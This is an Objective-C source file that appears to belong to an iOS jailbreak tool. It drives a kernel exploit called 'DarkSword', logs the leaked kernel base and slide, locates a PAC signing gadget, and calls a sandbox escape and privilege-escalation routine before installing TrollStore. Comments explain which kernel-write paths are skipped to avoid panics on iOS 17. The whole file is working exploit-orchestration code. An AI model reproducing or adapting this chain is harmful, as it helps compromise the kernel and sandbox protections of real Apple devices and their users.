#import "LaraBridge.h"
#import "PEBypass.h"
#import "TIDLogger.h"
#import "TIDRecovery.h"

#include <unistd.h>
#include "Lara/darksword.h"
#include "Lara/offsets.h"
#include "Lara/utils.h"
#include "Lara/TaskRop/pac.h"

static void TIDLaraLog(const char *message)
{
	if (!message) return;
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[lara] %s", message]];
}

static void TIDLaraProgress(double progress)
{
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[lara] %d%%", (int)(progress * 100)]];
}

BOOL TIDRunLaraDarkSword(void)
{
	[[TIDLogger sharedLogger] log:@"Running DarkSword exploit from lara (rooootdev)"];

	ds_set_log_callback(TIDLaraLog);
	ds_set_progress_callback(TIDLaraProgress);

	init_offsets();
	offsets_init();

	int result = ds_run();
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[lara] ds_run result=%d ready=%d", result, ds_is_ready() ? 1 : 0]];
	if (result != 0 || !ds_is_ready()) {
		NSString *reason = [NSString stringWithFormat:@"DarkSword failed (code %d, ready=%d) - offset/patch problem",
		                    result, ds_is_ready() ? 1 : 0];
		[[TIDLogger sharedLogger] log:reason];
		[[TIDRecovery shared] setError:reason];
		[[TIDLogger sharedLogger] userError:reason];
		[[TIDLogger sharedLogger] flushSync];
		return NO;
	}

	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"kernel_base: 0x%llx", (unsigned long long)ds_get_kernel_base()]];
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"kernel_slide: 0x%llx", (unsigned long long)ds_get_kernel_slide()]];
	[[TIDLogger sharedLogger] log:@"[stage] darksword-ok"];
	[[TIDRecovery shared] setStage:@"darksword-ok" detail:nil];
	// The exploit itself is a common reboot point, so report progress now.
	[[TIDLogger sharedLogger] flushSync];
	return YES;
}

BOOL TIDRunPacSetup(void)
{
	[[TIDLogger sharedLogger] log:@"Checking PAC (TaskRop/pac.m from lara)"];
	BOOL works = pacsignworks();
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"PAC signing %@", works ? @"available" : @"unavailable"]];
	uint64_t gadget = findpacia();
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"pacia gadget: 0x%llx", (unsigned long long)gadget]];
	if (gadget == 0) {
		NSString *reason = @"PAC gadget not found (findpacia returned 0); kernel pointers would be invalid";
		[[TIDLogger sharedLogger] log:reason];
		[[TIDRecovery shared] setError:reason];
		[[TIDLogger sharedLogger] userError:reason];
		[[TIDLogger sharedLogger] flushSync];
		return NO;
	}
	[[TIDLogger sharedLogger] log:@"[stage] pac-ok"];
	[[TIDRecovery shared] setStage:@"pac-ok" detail:nil];
	[[TIDLogger sharedLogger] flushSync];
	return YES;
}

BOOL TIDRunSandboxBypass(void)
{
	[[TIDLogger sharedLogger] log:@"Unsandboxing with SAFE-PE-v12 (Dopamine minimal field writes + settings-controlled fallback)"];
	[[TIDLogger sharedLogger] log:@"Disabled Lara sbx_ucredbyproc/SMR/proc-list fallbacks: they dereference guessed kernel pointers and can panic iOS 17"];
	[[TIDLogger sharedLogger] log:@"Skipping Lara sbx_escape chain patching: it rewrites sandbox extension objects in kernel memory and can panic iOS 17; the single label write removes the policy instead"];
	[[TIDLogger sharedLogger] log:@"[stage] pe-start"];
	[[TIDRecovery shared] setStage:@"pe-start" detail:nil];

	// Everything up to this point must reach the bridge before kernel writes.
	[[TIDLogger sharedLogger] flushSync];

	// Lara's sbx_elevate() is marked "broken" upstream and steals launchd's
	// ucred without refcounting, which caused reboots. Never call it.
	if (!TIDAcquireRootAndUnsandbox()) {
		// PEBypass already recorded the exact failing stage and reason.
		[[TIDLogger sharedLogger] log:[NSString stringWithFormat:
		    @"Privilege escalation failed (uid=%d gid=%d)", getuid(), getgid()]];
		[[TIDLogger sharedLogger] flushSync];
		return NO;
	}

	[[TIDLogger sharedLogger] log:@"[stage] pe-success"];
	[[TIDRecovery shared] setStage:@"pe-success" detail:nil];
	[[TIDLogger sharedLogger] log:@"Sandbox bypass and privilege escalation succeeded; installing TrollStore now"];
	[[TIDLogger sharedLogger] flushSync];
	return YES;
}
